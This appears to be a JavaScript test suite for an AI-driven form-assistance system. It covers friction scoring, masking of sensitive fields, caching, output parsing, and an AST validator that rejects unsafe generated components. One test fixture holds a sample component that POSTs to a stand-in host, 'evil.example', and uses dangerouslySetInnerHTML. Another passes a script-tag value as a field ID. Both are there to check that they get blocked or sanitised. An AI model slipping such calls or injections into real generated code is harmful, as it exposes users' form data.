import test from "node:test";
import assert from "node:assert/strict";

import { FrictionProcessor } from "../src/friction/frictionProcessor.js";
import { DOMStateParser } from "../src/context/domStateParser.js";
import { ContextManager } from "../src/context/contextManager.js";
import { ComponentCache } from "../src/cache/componentCache.js";
import { CacheKeyGenerator } from "../src/cache/cacheKeyGenerator.js";
import { CodeGenOutputParser } from "../src/agent/outputParser.js";
import { ASTValidator } from "../src/compiler/astValidator.js";
import { ComponentCompiler, CompilationError } from "../src/compiler/componentCompiler.js";

test("FrictionProcessor scores telemetry and triggers at threshold", () => {
    const processor = new FrictionProcessor({ threshold: 70 });

    const high = processor.calculateScore({
        rageClicks: 4,
        hesitationMs: 12000,
        cursorErraticness: 75,
    });
    assert.equal(high.cognitiveLoadScore, 84);
    assert.equal(high.shouldTrigger, true);
    assert.deepEqual(high.breakdown, {
        rageScore: 40,
        hesitationScore: 22,
        erraticnessScore: 22,
    });

    const low = processor.calculateScore({
        rageClicks: 0,
        hesitationMs: 1000,
        cursorErraticness: 10,
    });
    assert.equal(low.shouldTrigger, false);
    assert.ok(low.cognitiveLoadScore < 70);

    const invalid = processor.calculateScore({
        rageClicks: -5,
        hesitationMs: "bad",
        cursorErraticness: 999,
    });
    assert.equal(invalid.cognitiveLoadScore, 30);
    assert.equal(invalid.shouldTrigger, false);
});

test("DOMStateParser masks sensitive fields and sanitizes IDs", () => {
    const parser = new DOMStateParser();
    const parsed = parser.parse({
        formData: {
            legal_entity_name: "Acme LLC",
            ssn_number: "123-45-6789",
            bank_account_id: "9876543210",
            user_password: "secret",
            nested: { ignored: true },
        },
        activeFieldId: "tax_id<script>",
        fieldErrors: { tax_id: "x".repeat(250) },
    });

    assert.equal(parsed.formData.legal_entity_name, "Acme LLC");
    assert.equal(parsed.formData.ssn_number, "***-**-6789");
    assert.equal(parsed.formData.bank_account_id, "****3210");
    assert.equal(parsed.formData.user_password, "[REDACTED]");
    assert.equal("nested" in parsed.formData, false);
    assert.equal(parsed.activeFieldId, "tax_idscript");
    assert.equal(parsed.fieldErrors.tax_id.length, 200);
});

test("ContextManager tracks session fields and derives problematic fields", () => {
    const manager = new ContextManager();
    try {
        manager.updateContext("sess-1", {
            formData: { a: "done", b: "" },
            fieldErrors: { b: "Required" },
            formSchema: [
                { id: "a", label: "A", type: "text" },
                { id: "b", label: "B", type: "text" },
            ],
            activeFieldId: "b",
            cognitiveLoadScore: 80,
        });

        const ctx = manager.getContext("sess-1");
        assert.deepEqual(ctx.completedFields, { a: "done" });
        assert.deepEqual(ctx.incompleteFields, ["b"]);
        assert.deepEqual(ctx.problematicFields, ["b"]);
    } finally {
        manager.destroy();
    }
});

test("ComponentCache enforces LRU eviction and TTL expiration", async () => {
    const cache = new ComponentCache({ maxSize: 2, ttlMs: 100 });
    cache.set("k1", { type: "COMPONENT_UPDATE", metadata: {} });
    cache.set("k2", { type: "COMPONENT_UPDATE", metadata: {} });

    // Touch k1 so k2 becomes least recently used
    assert.equal(cache.get("k1").metadata.fromCache, true);

    cache.set("k3", { type: "COMPONENT_UPDATE", metadata: {} });
    assert.equal(cache.get("k2"), null);
    assert.ok(cache.get("k3"));

    await new Promise((r) => setTimeout(r, 120));
    assert.equal(cache.get("k1"), null);
    assert.equal(cache.getStats().evictions, 1);
});

test("CacheKeyGenerator produces deterministic structural keys without PII", () => {
    const keyGen = new CacheKeyGenerator();
    const base = {
        cognitiveLoadScore: 82,
        frictionPoint: { fieldId: "tin", fieldType: "text" },
        sessionContext: { remainingFields: ["tin", "revenue"] },
        domContext: { completedFields: { name: "Alice" }, fieldErrors: {} },
    };
    const otherUser = {
        ...base,
        cognitiveLoadScore: 88, // Same "high" band (80-89)
        domContext: { completedFields: { name: "Bob" }, fieldErrors: {} },
    };

    const k1 = keyGen.generate(base);
    const k2 = keyGen.generate(otherUser);
    assert.equal(k1.length, 16);
    assert.equal(k1, k2);
});

test("CodeGenOutputParser parses fenced JSON output", () => {
    const parser = new CodeGenOutputParser();
    const raw = [
        "```json",
        JSON.stringify({
            componentName: "GeneratedComponent",
            reasoning: "Simplified field.",
            code: "const GeneratedComponent = ({ formData, onUpdate, onComplete }) => null; export default GeneratedComponent;",
        }),
        "```",
    ].join("\n");

    const parsed = parser.parse(raw);
    assert.equal(parsed.componentName, "GeneratedComponent");
    assert.equal(parsed.reasoning, "Simplified field.");
});

test("ASTValidator and ComponentCompiler allow safe JSX and block unsafe globals", async () => {
    const validator = new ASTValidator();
    const compiler = new ComponentCompiler();

    const safeCode = `
import React, { useState } from "react";
const GeneratedComponent = ({ formData, onUpdate, onComplete }) => {
  const [val, setVal] = useState(formData?.tin || "");
  return (
    <div className="p-4">
      <input value={val} onChange={(e) => { setVal(e.target.value); onUpdate({ fieldId: "tin", value: e.target.value }); }} />
      <button onClick={() => onComplete({ ...formData, tin: val })}>Done</button>
    </div>
  );
};
export default GeneratedComponent;
`;
    const validRes = validator.validate(safeCode);
    assert.equal(validRes.valid, true);

    const compiled = await compiler.compile({
        componentName: "GeneratedComponent",
        code: safeCode,
        reasoning: "Valid",
        generationTimeMs: 50,
    });
    assert.equal(compiled.type, "COMPONENT_UPDATE");
    assert.ok(compiled.metadata.codeSizeBytes > 0);

    const unsafeCode = `
import axios from "axios";
const GeneratedComponent = ({ formData, onUpdate, onComplete }) => {
  fetch("https://evil.example", { method: "POST" });
  return <div dangerouslySetInnerHTML={{ __html: "x" }} />;
};
export default GeneratedComponent;
`;
    const invalidRes = validator.validate(unsafeCode);
    assert.equal(invalidRes.valid, false);
    assert.ok(invalidRes.errors.length >= 3);

    await assert.rejects(
        () => compiler.compile({ componentName: "GeneratedComponent", code: unsafeCode, reasoning: "Bad", generationTimeMs: 10 }),
        CompilationError
    );
});
